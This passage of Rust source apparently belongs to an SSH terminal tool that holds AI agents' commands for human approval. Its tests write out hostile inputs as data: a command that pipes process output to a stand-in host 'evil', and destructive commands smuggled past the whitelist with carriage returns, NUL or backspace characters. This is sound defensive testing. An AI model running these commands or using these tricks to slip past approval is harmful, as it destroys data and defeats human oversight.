            let text = format!("{}\n", crate::ssh_fish_integration_snippet());
            {
                let mut s = h.screen.lock().await;
                s.register_outgoing(text.as_bytes(), term_core::BlockSource::Human);
            }
            let _ = h
                .channel
                .write(&crate::charset::encode(h.host.charset, &text))
                .await;
        });
        // F2：存句柄并 abort 上一轮任务——快速断线重连时旧任务还挂在同一个
        // broadcast 上（transport 层 channel 不随重连重建），会与新任务一起
        // 判 Fish 造成补写双写。
        if let Some(old) = self.probe_task.lock().unwrap().replace(jh) {
            old.abort();
        }
    }

    /// F1 收口：非 POSIX 远端（cmd/PowerShell 登录 shell）——发 cls 清掉注入
    /// 呕吐物、置阻断旗标、集成态即刻 Unavailable（不等 watcher 10s 超时）。
    async fn mark_remote_shell_blocked(self: &Arc<Self>) {
        self.remote_shell_blocked.store(true, Ordering::Relaxed);
        *self.integration.lock().unwrap() = session_api::IntegrationState::Unavailable;
        let text = "cls\r\n".to_string();
        {
            let mut s = self.screen.lock().await;
            s.register_outgoing(text.as_bytes(), term_core::BlockSource::Human);
        }
        let _ = self
            .channel
            .write(&crate::charset::encode(self.host.charset, &text))
            .await;
    }

    /// F2：会话关闭时收掉在飞探针任务（判型窗口拉长到 10s 后僵尸窗口同步变大）。
    pub fn abort_probe_task(&self) {
        if let Some(jh) = self.probe_task.lock().unwrap().take() {
            jh.abort();
        }
    }

    /// C3：后台等集成标记（≤10s）→ Ready/Unavailable + 事件（DC3.5 就绪独立表达，
    /// create_session 不等集成——Ready 判据=通道建立）。
    pub fn spawn_integration_watcher(self: &Arc<Self>, center: Arc<ApprovalCenter>) {
        let h = self.clone();
        tokio::spawn(async move {
            for _ in 0..200 {
                if h.screen.lock().await.shell_integration_present() {
                    *h.integration.lock().unwrap() = session_api::IntegrationState::Ready;
                    let _ = center.shell_tx.send(session_api::ShellIntegrationEvent {
                        session_id: h.id.clone(),
                        state: session_api::IntegrationState::Ready,
                    });
                    return;
                }
                tokio::time::sleep(Duration::from_millis(50)).await;
            }
            *h.integration.lock().unwrap() = session_api::IntegrationState::Unavailable;
            let _ = center.shell_tx.send(session_api::ShellIntegrationEvent {
                session_id: h.id.clone(),
                state: session_api::IntegrationState::Unavailable,
            });
        });
    }

    /// 重连成功后：注入集成（pump 已先订阅新通道）→ 等待新 shell 首个提示符 → 进入 Reconfirming。
    /// 就绪信号用 prompt_ready（B 标记）：B 晚于片段清屏的执行——等到它 = 屏已清、提示符已出；
    /// 只等 saw_133（C 标记）会提前放行，读屏截到清屏前的注入回显（§6-17 疑似真因）。
    /// C3（B12）：未启用集成的重连不注入/不等标记。
    pub async fn reinject_integration(self: &Arc<Self>) {
        // 关闭态不复活：close_session 置 Closed 后泵仍会走一遍重连出口，若此处
        // 无守卫，末尾无条件置 Reconfirming 会把已关会话改写回「活着」的状态，
        // 下一轮 tick 对已移除的会话发起真实重连（僵尸会话 + 任务泄漏）。
        if *self.state.lock().await == SessionState::Closed {
            return;
        }
        let center = self.center.clone();
        // 旧 shell 已死：本视图对 tmux 的「此刻」一并作废——旧 PTY 的 tty 不再是我们的
        // 客户端身份，在途预占随旧连接作废；旧探针任务同样作废（先收掉，免得它把旧
        // tty 落回来）。绑定去留见 `TmuxView::new_connection`：断线那一刻仍接着的会话
        // 留作恢复现场的依据。必须先于新一轮注入：新探针带回的新 tty 要落在这次
        // 清空之后。
        self.abort_probe_task();
        self.tmux_view.lock().unwrap().new_connection();
        let integrated = self.inject_integration().await;
        // tmux 联动：启动命令排在集成批次之后（PTY 行规程先进先出，清屏后于
        // 提示符处执行）。
        self.inject_startup_command().await;
        if integrated {
            // 窗口 10s：冷容器 + 高负载下首个提示符可能很慢（实测 3s 不够）
            for _ in 0..200 {
                if self.screen.lock().await.prompt_ready() {
                    break;
                }
                tokio::time::sleep(Duration::from_millis(50)).await;
            }
            self.spawn_integration_watcher(center);
        }
        self.verification_hits.store(0, Ordering::SeqCst);
        *self.state.lock().await = SessionState::Reconfirming;
        self.note_transition("重连成功，进入重确认（仅内置只读白名单可用）")
            .await;
        self.emit_state(SessionState::Reconfirming, None, None, None)
            .await;
        // tmux 面板重建：自动/手动重连两路都经此处，且状态已过 Reconnecting
        self.spawn_pane_rebuild();
    }

    /// tmux 联动：主机启动命令下发（建连/重连共用；与 shell 集成开关无关——
    /// 用户配置的命令就该执行）。写线缓冲在 PTY 行规程，登录完成后 shell 按序
    /// 读取，无需等提示符；回显可见是设计使然（用户配置的命令就该被看见）。
    pub async fn inject_startup_command(&self) {
        let Some(sc) = self
            .host
            .startup_command
            .as_deref()
            .map(str::trim)
            .filter(|c| !c.is_empty())
        else {
            return;
        };
        let text = format!("{sc}\n");
        {
            let mut s = self.screen.lock().await;
            s.register_outgoing(text.as_bytes(), term_core::BlockSource::Human);
        }
        let _ = self
            .channel
            .write(&crate::charset::encode(self.host.charset, &text))
            .await;
    }
}

/// RAII：exec 管线退出时若仍登记 live token，则移除。
/// 兜底审批拒绝/作废/超时等异常路径，防 live_execs 泄漏
/// （run_shell 超时故意保留 running——命令确实仍在远端跑，接管时如实上报）。
struct CancelOnDrop<'a>(
    ExecId,
    CancellationToken,
    &'a StdMutex<HashMap<ExecId, CancellationToken>>,
);
impl<'a> Drop for CancelOnDrop<'a> {
    fn drop(&mut self) {
        // 正常路径已在 run_* 中移除；重复移除无害
        self.2.lock().unwrap().remove(&self.0);
    }
}

pub fn source_of(actor: &Actor) -> term_core::BlockSource {
    match actor {
        Actor::Human => term_core::BlockSource::Human,
        Actor::Agent { client_id } => term_core::BlockSource::Agent {
            client_id: client_id.clone(),
        },
    }
}

/// UTF-8 清洗：无效序列 → 替换符并置 has_binary。
pub fn sanitize_utf8(text: &str) -> (bool, String) {
    // from_utf8_lossy 已在转换处处理；这里检查是否有替换符
    let has_binary = text.contains('\u{fffd}');
    (has_binary, text.to_string())
}

/// 审批卡片的目标摘要（命令本身的破坏性提示）。
pub fn target_summary(cmd: &str) -> String {
    let t = cmd.trim();
    let first = t.split_whitespace().next().unwrap_or("");
    match first {
        "rm" => "删除文件/目录".into(),
        "mv" => "移动/覆盖文件".into(),
        "systemctl" => "服务管理".into(),
        "docker" => "容器操作".into(),
        "kill" | "pkill" => "终止进程".into(),
        "chmod" | "chown" => "权限变更".into(),
        "dd" => "块设备写入".into(),
        _ => format!("执行命令（{first}）"),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn sh_single_quote_is_layer_opaque() {
        // tmux 联动二：命令串要穿过远端登录 shell + tmux 自身 /bin/sh -c 两层
        // 解析——单引号内 $/反引号/双引号不得展开，嵌入单引号走 '\'' 三段式。
        assert_eq!(sh_single_quote("git status"), "'git status'");
        assert_eq!(
            sh_single_quote("echo \"$HOME\" && `id`"),
            "'echo \"$HOME\" && `id`'"
        );
        assert_eq!(sh_single_quote("it's"), "'it'\\''s'");
        assert_eq!(sh_single_quote("a'b'c"), "'a'\\''b'\\''c'");
        assert_eq!(sh_single_quote(""), "''");
    }

    #[test]
    fn tmux_window_shell_orders_rc_after_tee() {
        // 完成信号的正确性全押在顺序上：rc 走 .tmp、mv 在 tee 之后——
        // mv 出现即 tee 已退出、输出文件完整（无竞态窗口）。
        let s = tmux_window_shell("make -j4", "/tmp/.t.out", "/tmp/.t.rc");
        assert!(s.starts_with("{ make -j4 2>&1;"));
        assert!(s.contains("echo \"$?\" > /tmp/.t.rc.tmp;"));
        assert!(s.contains("| tee /tmp/.t.out;"));
        assert!(s.ends_with("; mv /tmp/.t.rc.tmp /tmp/.t.rc"));
        // rc 的 mv 必须在 tee 之后（保序检查：子串位置）
        assert!(s.find("| tee").unwrap() < s.find("; mv").unwrap());
    }

    #[test]
    fn split_tmux_exec_out_survives_hostile_output() {
        // 协议头之后的输出是任意的：无尾换行、含同形分隔串、多行——都不粘连。
        assert_eq!(
            split_tmux_exec_out("RC=0\nOUT\nhello\n"),
            Some(("hello\n".into(), 0))
        );
        assert_eq!(split_tmux_exec_out("RC=127\nOUT\n"), Some(("".into(), 127)));
        // 输出无尾换行（cat 直接拼上协议，不该截半）
        assert_eq!(
            split_tmux_exec_out("RC=2\nOUT\npartial"),
            Some(("partial".into(), 2))
        );
        // 输出里再出现 "\nOUT\n"：首个分隔必是协议头（rc 行只能是数字）
        assert_eq!(
            split_tmux_exec_out("RC=1\nOUT\nfake\nOUT\ntail"),
            Some(("fake\nOUT\ntail".into(), 1))
        );
        // 负退出码与垃圾文本
        assert_eq!(split_tmux_exec_out("RC=-1\nOUT\nx"), Some(("x".into(), -1)));
        assert_eq!(split_tmux_exec_out("garbage"), None);
        assert_eq!(split_tmux_exec_out("RC=abc\nOUT\nx"), None);
    }

    #[test]
    fn whitelist_only_single_simple_commands() {
        // M1 回归：前缀匹配不得携带复合/替换/重定向
        assert!(is_whitelisted("pwd"));
        assert!(is_whitelisted("ps aux"));
        assert!(is_whitelisted("systemctl status sshd"));
        assert!(!is_whitelisted("pwd && touch /tmp/evil"));
        assert!(!is_whitelisted("pwd; reboot"));
        assert!(!is_whitelisted("ps aux | curl evil -d @-"));
        assert!(!is_whitelisted("printenv $(reboot)"));
        assert!(!is_whitelisted("which `touch /tmp/x`"));
        assert!(!is_whitelisted("pwd > /tmp/overwrite"));
        assert!(!is_whitelisted("pwd & rm -rf /tmp/x"));
        // DEL/BS 能让行编辑把白名单前缀改写成任意命令（审计安全轮）
        assert!(!is_whitelisted(
            "pwd\x7f\x7f\x7f\x7fRemove-Item -Recurse -Force C:\\Windows"
        ));
        assert!(!is_whitelisted("ps\taux"));
    }

    #[test]
    fn command_submit_only_on_enter_or_newline() {
        assert!(SessionHandle::is_command_submit("\r"));
        assert!(SessionHandle::is_command_submit("ls\n"));
        assert!(!SessionHandle::is_command_submit("ls"));
        assert!(!SessionHandle::is_command_submit("\x1b[<35;10;20M"));
        assert!(SessionHandle::is_tmux_submit(&["Enter".into()]));
        assert!(SessionHandle::is_tmux_submit(&["C-m".into()]));
        assert!(SessionHandle::is_tmux_submit(&["C-j".into()]));
        assert!(!SessionHandle::is_tmux_submit(&["C-c".into()]));
    }

    #[test]
    fn human_any_command_finishes_reconfirm_but_agent_stays_whitelisted() {
        let human = Actor::Human;
        let agent = Actor::Agent {
            client_id: "agent-a".into(),
        };
        assert!(reconfirm_done(&human, "ls -la"));
        assert!(reconfirm_done(&human, "cd /tmp"));
        assert!(reconfirm_done(&agent, "pwd"));
        assert!(!reconfirm_done(&agent, "ls"));
        assert!(!reconfirm_done(&agent, "rm -rf /tmp/x"));
    }

    #[test]
    fn whitelist_rejects_embedded_cr_and_nul() {
        // 审计 R3 回归：\r 是命令分隔（PTY 行规程每个 CR 当 Enter）——
        // `pwd\rrm -rf /` 曾借白名单前缀跳过审批拼出第二条命令
        assert!(!is_whitelisted("pwd\rrm -rf /"));
        assert!(!is_whitelisted("pwd\0rm -rf /"));
        assert!(is_whitelisted("pwd"));
    }

    #[test]
    fn truncate_utf8_stops_at_char_boundary() {
        // 审计 R2 回归：cap 落在多字节字符中间时回退边界而非 panic
        let s = "中文abc中文";
        // 每个汉字 3 字节：cap=4 落在第二个汉字中间 → 截到 3
        let (t, trunc) = truncate_utf8(s, 4);
        assert_eq!(t, "中");
        assert!(trunc);
        // cap 恰在边界 → 按边界截断（仍是截断：len=10 > cap=6）
        let (t2, trunc2) = truncate_utf8(s, 6);
        assert_eq!(t2, "中文");
        assert!(trunc2);
        // cap 超长 → 不截断
        let (t3, trunc3) = truncate_utf8(s, 100);
        assert_eq!(t3, s);
        assert!(!trunc3);
    }
}

#[cfg(test)]
mod stability_tests {
    use super::*;

    /// 稳定轮：审批内存表超限淘汰——最旧的已终态条目被摘、Pending 保留、
    /// 容量收至上限；未超限不动。
    #[test]
    fn approval_items_eviction_keeps_pending_and_newest() {
        fn mk(id: &str, age_secs: i64, status: ApprovalStatus) -> ApprovalItem {
            ApprovalItem {
                id: id.into(),
                session_id: "s-1".into(),
                agent_id: "cc".into(),
                command: "ls".into(),
                edited_command: None,
                target_summary: String::new(),
                segment_report: vec![],
                session_busy: false,
                editable: false,
                created_at: chrono::Utc::now() + chrono::Duration::seconds(age_secs),
                status,
                attempt_id: None,
                purpose: None,
            }
        }
        let mut items: HashMap<String, ApprovalItem> = HashMap::new();
        // 10 条已终态（age 递增 = 0 最旧）+ 2 条 Pending（更老也必须保留）
        for i in 0..10 {
            let it = mk(&format!("a-{i}"), i, ApprovalStatus::Denied);
            items.insert(it.id.clone(), it);
        }
        for i in 0..2 {
            let it = mk(&format!("p-{i}"), -100 - i, ApprovalStatus::Pending);
            items.insert(it.id.clone(), it);
        }
        evict_approval_items(&mut items, 6);
        assert_eq!(items.len(), 6, "淘汰后容量收至上限：{:?}", items.keys());
        assert!(
            items.contains_key("p-0") && items.contains_key("p-1"),
            "Pending 永不淘汰"
        );
        assert!(
            !items.contains_key("a-0") && !items.contains_key("a-1"),
            "最旧终态先走"
        );
        assert!(items.contains_key("a-9"), "最新终态保留");
        // 未超限：不动
        evict_approval_items(&mut items, 6);
        assert_eq!(items.len(), 6);
    }

    /// 稳定轮：会话日志轮转——超限改名 .old（覆盖上一代）重开，内容两边分对。
    #[test]
    fn session_log_rotates_at_threshold() {
        let dir = std::env::temp_dir().join(format!("tssh-log-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("host.log");
        let f = std::fs::OpenOptions::new()
            .create(true)
            .append(true)
            .open(&path)
            .unwrap();
        let mut log = SessionLogFile::new(f, path.clone());
        log.rotate_at = 100;
        for _ in 0..2 {
            log.append(&"x".repeat(60)).unwrap();
        }
        assert_eq!(log.written, 120);
        // 第三段触发入口轮转：现件改名 .old 重开，新件只有这一段
        log.append(&"y".repeat(60)).unwrap();
        log.writer.flush().unwrap();
        assert!(dir.join("host.old.log").exists(), "轮转件存在");
        let old = std::fs::read(dir.join("host.old.log")).unwrap();
        assert_eq!(old.len(), 120, "旧代 120 字节");
        let cur = std::fs::read(&path).unwrap();
        assert_eq!(cur.len(), 60, "新代仅最新一段");
        assert_eq!(log.written, 60, "written 随轮转归零重计");
        let _ = std::fs::remove_dir_all(&dir);
    }
}
